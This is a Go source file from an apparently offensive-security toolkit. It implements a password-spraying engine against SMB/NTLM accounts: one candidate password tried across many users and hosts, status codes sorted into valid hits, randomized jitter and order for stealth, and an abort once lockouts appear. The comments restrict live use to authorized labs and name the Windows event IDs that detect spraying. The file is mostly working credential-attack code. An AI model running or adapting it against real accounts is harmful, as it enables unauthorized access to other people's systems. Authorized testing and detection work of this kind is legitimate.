package recon

// Lockout-aware password spraying.
//
// Password spraying tries ONE password against MANY accounts (the inverse of
// brute force) to stay under per-account lockout thresholds. The dangerous
// failure mode is locking out a whole environment, so the safety logic — one
// attempt per account, randomized order, crypto/rand jitter between attempts,
// and an immediate abort once lockouts are observed — is the point of this
// engine and is fully unit-tested offline.
//
// HONESTY CONTRACT:
//   - The engine here (ordering, jitter, one-attempt-per-account, lockout
//     abort, dry-run) is transport-agnostic and unit-tested with an injected
//     AuthFunc. No live target is touched by the tests.
//   - The real SMB auth backend is injected by the command layer
//     (lateral.SMBAuth + ClassifyNTStatus); running it against live accounts is
//     an authorized-lab-only activity.
//   - A password-policy PRE-check (reading the lockout threshold via SAMR
//     before spraying) is the ideal guard but depends on the SAMR opnum
//     stubs, which are a documented rest-gap (samr.go, ErrNotImplemented). Until
//     those land, this engine guards reactively: it aborts as soon as it sees
//     lockouts, rather than proving the threshold up front. That limitation is
//     surfaced in the report, not hidden.
//
// Detection (paired, honest): spraying is LOUD. Each failed attempt is a
// Windows Security 4625 (and 4771/4776 on the DC); a burst of 4625s across many
// accounts from one source is the canonical spray signature. Even lockout-safe
// spraying is high-detection — see detection/sigma for the paired rule.

import (
	"context"
	"crypto/rand"
	"fmt"
	"math/big"
	"sort"
	"strings"
	"time"
)

// Outcome is the classified result of a single authentication attempt.
type Outcome int

const (
	// OutcomeError means the attempt failed for a reason that does not reveal
	// whether the password was correct (network error, timeout, unknown status).
	OutcomeError Outcome = iota
	// OutcomeValid means the password is correct. This includes statuses that
	// confirm the credential even though logon was refused (expired password,
	// disabled account, must-change, account restriction).
	OutcomeValid
	// OutcomeInvalid means the password is wrong (logon failure / wrong password).
	OutcomeInvalid
	// OutcomeLocked means the account is locked out — the signal to back off.
	OutcomeLocked
)

func (o Outcome) String() string {
	switch o {
	case OutcomeValid:
		return "valid"
	case OutcomeInvalid:
		return "invalid"
	case OutcomeLocked:
		return "locked"
	default:
		return "error"
	}
}

// NT status codes (MS-ERREF 2.3.1) relevant to authentication outcomes.
const (
	statusSuccess            = 0x00000000
	statusWrongPassword      = 0xC000006A
	statusLogonFailure       = 0xC000006D
	statusAccountRestriction = 0xC000006E
	statusPasswordExpired    = 0xC0000071
	statusAccountDisabled    = 0xC0000072
	statusWrongPasswordCore  = 0xC0000149
	statusPasswordMustChange = 0xC0000224
	statusAccountLockedOut   = 0xC0000234
)

// ClassifyNTStatus maps an SMB/NTLM NTSTATUS to a spray Outcome. It is pure and
// unit-tested; the SMB backend (lateral.SMBAuth) supplies the raw status.
//
// Statuses that confirm the password is correct even though logon is refused
// (expired, disabled, must-change, account restriction) classify as Valid —
// the credential is a genuine hit worth reporting.
func ClassifyNTStatus(status uint32) Outcome {
	switch status {
	case statusSuccess:
		return OutcomeValid
	case statusAccountLockedOut:
		return OutcomeLocked
	case statusLogonFailure, statusWrongPassword, statusWrongPasswordCore:
		return OutcomeInvalid
	case statusPasswordExpired, statusAccountDisabled, statusPasswordMustChange, statusAccountRestriction:
		return OutcomeValid
	default:
		return OutcomeError
	}
}

// Jitter bounds the crypto/rand delay inserted before each attempt.
type Jitter struct {
	Min time.Duration
	Max time.Duration
}

// SprayConfig configures one spray run. The password is never logged or echoed
// back in any report.
type SprayConfig struct {
	Targets     []string // host or host:port entries
	Users       []string // account names
	Password    string   // the single candidate password (may be empty for a null/empty spray)
	Domain      string
	Protocol    string // "smb" today; recorded for future LDAP/WinRM backends
	Jitter      Jitter
	LockoutSafe bool // conservative mode: abort on the FIRST observed lockout
	MaxLockouts int  // abort after this many lockouts (default 1 in LockoutSafe, else 2)
	DryRun      bool // plan only: never invokes AuthFunc, no network contact

	// Policy, if non-nil, is a password policy read via SAMR before
	// spraying. It is ADVISORY ONLY and UNVERIFIED: the SAMR opnum chain is
	// spec-implemented and marshaling-tested but never validated against a live
	// DC (see samr.go). A known lockout threshold sharpens the operator warning;
	// it does NOT replace the reactive abort-on-lockout, which stays the real
	// safety control. A threshold of 1 (a single bad attempt locks) is flagged
	// as extreme risk in the report note.
	Policy *PasswordPolicy
}

// SprayResult is the outcome of a single (host, user) attempt.
type SprayResult struct {
	Host      string `json:"host"`
	User      string `json:"user"`
	Outcome   string `json:"outcome"`
	Success   bool   `json:"success"`
	Locked    bool   `json:"locked"`
	Attempted bool   `json:"attempted"`
	Error     string `json:"error,omitempty"`
}

// SprayReport is the operator-facing summary. It deliberately omits the
// password.
type SprayReport struct {
	Protocol    string        `json:"protocol"`
	Domain      string        `json:"domain,omitempty"`
	Targets     int           `json:"targets"`
	Users       int           `json:"users"`
	Attempts    int           `json:"attempts"`
	Valid       []SprayResult `json:"valid"`
	Results     []SprayResult `json:"results"`
	Lockouts    int           `json:"lockouts"`
	Aborted     bool          `json:"aborted"`
	AbortReason string        `json:"abort_reason,omitempty"`
	DryRun      bool          `json:"dry_run"`
	Note        string        `json:"note,omitempty"`
}

// AuthFunc performs one authentication attempt. It returns the classified
// Outcome and an error describing transport/other failures (OutcomeError). The
// engine injects this so the safety logic is testable without a live target.
type AuthFunc func(ctx context.Context, host, user, password string) (Outcome, error)

// Spray runs the configured spray, applying the lockout-safety controls. The
// AuthFunc is only invoked when DryRun is false. The run stops early (Aborted)
// once the lockout budget is exhausted or the context is cancelled.
func Spray(ctx context.Context, cfg SprayConfig, auth AuthFunc) (SprayReport, error) {
	if len(cfg.Targets) == 0 {
		return SprayReport{}, fmt.Errorf("spray: no targets")
	}
	if len(cfg.Users) == 0 {
		return SprayReport{}, fmt.Errorf("spray: no users")
	}
	if !cfg.DryRun && auth == nil {
		return SprayReport{}, fmt.Errorf("spray: no auth backend")
	}

	maxLockouts := cfg.MaxLockouts
	if maxLockouts <= 0 {
		if cfg.LockoutSafe {
			maxLockouts = 1
		} else {
			maxLockouts = 2
		}
	}

	report := SprayReport{
		Protocol: cfg.Protocol,
		Domain:   cfg.Domain,
		Targets:  len(cfg.Targets),
		Users:    len(cfg.Users),
		DryRun:   cfg.DryRun,
		Note:     sprayNote(cfg.Policy),
	}

	for _, host := range cfg.Targets {
		order := secureShuffle(cfg.Users)
		for _, user := range order {
			if err := ctx.Err(); err != nil {
				report.Aborted = true
				report.AbortReason = "context cancelled: " + err.Error()
				return report, nil
			}

			res := SprayResult{Host: host, User: user}
			if cfg.DryRun {
				res.Outcome = "planned"
				report.Results = append(report.Results, res)
				continue
			}

			if err := sleepJitter(ctx, cfg.Jitter); err != nil {
				report.Aborted = true
				report.AbortReason = "context cancelled during jitter: " + err.Error()
				report.Results = append(report.Results, res)
				return report, nil
			}

			outcome, err := auth(ctx, host, user, cfg.Password)
			res.Attempted = true
			res.Outcome = outcome.String()
			report.Attempts++
			switch outcome {
			case OutcomeValid:
				res.Success = true
				report.Valid = append(report.Valid, res)
			case OutcomeLocked:
				res.Locked = true
				report.Lockouts++
			case OutcomeError:
				if err != nil {
					res.Error = err.Error()
				}
			}
			report.Results = append(report.Results, res)

			if report.Lockouts >= maxLockouts {
				report.Aborted = true
				report.AbortReason = fmt.Sprintf("lockout budget reached (%d) — aborting to protect remaining accounts", maxLockouts)
				return report, nil
			}
		}
	}
	return report, nil
}

// sprayNote builds the report note. Without a policy the guard is purely
// reactive; with a SAMR-derived policy the (UNVERIFIED) lockout threshold is
// surfaced, and a threshold of 1 is flagged as extreme risk.
func sprayNote(pol *PasswordPolicy) string {
	base := "Spraying is high-detection (Event 4625/4771). "
	if pol == nil {
		return base + "Lockout threshold not pre-read (no SAMR policy supplied); " +
			"the engine aborts reactively after observing lockouts."
	}
	if pol.LockoutThresh == 0 {
		return base + "SAMR-read policy reports NO lockout threshold (accounts do not lock) — " +
			"UNVERIFIED (SAMR opnums not live-DC-validated); the reactive abort still applies."
	}
	note := fmt.Sprintf("%sSAMR-read lockout threshold = %d bad attempts — UNVERIFIED advisory "+
		"(SAMR opnums not live-DC-validated). One attempt per account keeps this run under the "+
		"threshold; the reactive abort remains the real safety control.", base, pol.LockoutThresh)
	if pol.LockoutThresh == 1 {
		note += " EXTREME RISK: a single bad attempt locks an account — verify badPwdCount is 0 before spraying."
	}
	return note
}

// sleepJitter waits a crypto/rand duration in [Min,Max]. A non-positive Max
// disables the delay (used by tests). The wait is cancellable via ctx.
func sleepJitter(ctx context.Context, j Jitter) error {
	if j.Max <= 0 || j.Max < j.Min {
		return ctx.Err()
	}
	span := int64(j.Max - j.Min)
	d := j.Min
	if span > 0 {
		n, err := rand.Int(rand.Reader, big.NewInt(span))
		if err != nil {
			return err
		}
		d += time.Duration(n.Int64())
	}
	if d <= 0 {
		return ctx.Err()
	}
	t := time.NewTimer(d)
	defer t.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-t.C:
		return nil
	}
}

// secureShuffle returns a crypto/rand permutation of in (Fisher-Yates), leaving
// the input untouched. Randomized order avoids a predictable "walk the user
// list top-to-bottom" signature.
func secureShuffle(in []string) []string {
	out := append([]string(nil), in...)
	for i := len(out) - 1; i > 0; i-- {
		n, err := rand.Int(rand.Reader, big.NewInt(int64(i+1)))
		if err != nil {
			// Fall back to a stable order rather than panicking; ordering is a
			// stealth nicety, not a safety control.
			sort.Strings(out)
			return out
		}
		j := int(n.Int64())
		out[i], out[j] = out[j], out[i]
	}
	return out
}

// SplitList parses a comma/space-separated operator argument into a trimmed,
// de-duplicated, non-empty list (targets or users).
func SplitList(s string) []string {
	fields := strings.FieldsFunc(s, func(r rune) bool { return r == ',' || r == ' ' || r == '\t' })
	seen := make(map[string]struct{}, len(fields))
	out := make([]string, 0, len(fields))
	for _, f := range fields {
		f = strings.TrimSpace(f)
		if f == "" {
			continue
		}
		if _, dup := seen[f]; dup {
			continue
		}
		seen[f] = struct{}{}
		out = append(out, f)
	}
	return out
}
